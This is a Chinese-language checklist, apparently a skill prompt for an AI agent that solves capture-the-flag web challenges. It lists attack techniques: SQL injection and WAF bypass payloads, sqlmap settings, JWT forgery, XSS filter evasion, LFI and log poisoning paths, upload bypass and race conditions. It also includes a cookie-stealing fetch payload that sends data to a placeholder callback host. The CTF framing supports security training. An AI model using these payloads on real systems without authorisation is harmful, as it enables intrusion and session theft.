# Web Security Skill Checklist（Web 触发器 + Top 6 检查清单）

**触发器**：目标为 HTTP(S) 应用（题面含 URL/登录/接口/前端页面）。优先工具：`http_client`（`session_name` 分罐，自动跨轮继承）、`batch_probe`（`fuzz_payloads` 批量聚类探 WAF/XSS/SSTI；`race_burst` 同步并发竞争）、`browser_inspect`（JS/DOM/Bot）、`callback_listener`（盲打回连）、`python_exec`（盲注二分/JWT/pytesseract）、`bash_exec`（`ffuf`/`sqlmap` 限速参数）、`query_ledger`/`search_docs`。

**Top 6 高命中检查清单**
1. **测绘与隐藏入口**：GET `/` 记 `Server`/`X-Powered-By`/`Set-Cookie`/框架特征；第一时间核查 `robots.txt`、JS 硬编码端点与注释（`curl -s <js> | grep -oE '"/[a-zA-Z0-9_/.-]+"'`）、注释版本号、隐藏注册/密码重置参数、Cookie 字段签名与序列规律（可伪造/预测的会话字段）；目录枚举交给 `ffuf -w /app/wordlists/common_web.txt -maxtime 25 -t 20`；每个端点立黑板 `target`（`surface_type=http_route`）。
2. **鉴权 / 会话 / 越权**：每角色一个 `session_name` 罐（`user`/`admin`），所有路由 × 所有角色罐交叉重放测 IDOR；`python_exec`+pyjwt 免验解码后依次试 `alg=none`、RS256→HS256、`kid` 路径、弱密钥表。
3. **SQLi 与 WAF 绕过**：`'`/`' OR 1=1--`/`' AND SLEEP(3)--` 判 oracle；**盲注一律 `python_exec` 按 ASCII 二分脚本提取**（禁手猜，`save_name` 复用）；快检用 `sqlmap --batch --threads=3 --timeout=8 --retries=1 --level=2 --risk=1 --technique=BEU`；WAF 拦关键字按序换：URL/双重编码 → 大小写 → `/**/` → HPP → chunked。
4. **XSS 迭代绕过（区分两种场景）**：**服务端回显/自带校验 Bot**（提交后返回过滤提示/报错/Flag）→ 用 `http_client`/`python_exec` 逐轮观察服务端拦截提示与标签剥离规则，系统迭代免过滤标签、事件属性、大小写/编码变形（`<img`→`<svg`→`<details`；`onerror`→`onanimationstart`；大小写混排/双重编码/换行拆分），**不要盲目干等 `callback_listener`**；**外部 Admin Bot 访问你的链接 / DOM XSS** → 才用 `callback_listener start` → 注入 `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))` → `poll`，DOM 场景配 `browser_inspect` 确认真实渲染。
5. **LFI / 上传 / 伪协议联动**：先测 `../` 相对深度层级与绝对路径拒绝提示（拒绝绝对路径时改用相对穿越探针与常见 Web 路径锚点确认读写边界）；上传按「后缀白名单 → MIME 校验 → 内容/魔数校验」顺序逐层绕过；LFI 与上传/日志投毒联动（`/var/log/`、`/proc/self/environ`、`php://filter`、`phar://`）；SSRF/XXE 盲打一律 `callback_listener` 实证。
6. **并发竞争与多 Flag 节奏**：`python_exec` 并发请求打双花/限购/TOCTOU，脚本 `save_name`；`PARTIAL FLAG ACCEPTED` → 回黑板目标清单继续（子域/其他角色/管理面板各藏 Flag），全部工具实证后再 `submit_flag`。

**按需查手册**：`search_docs(query="web_patterns ...")` 拉 XSS 过滤迭代、LFI 上传链、隐藏入口枚举、ffuf/sqlmap 规范细节。
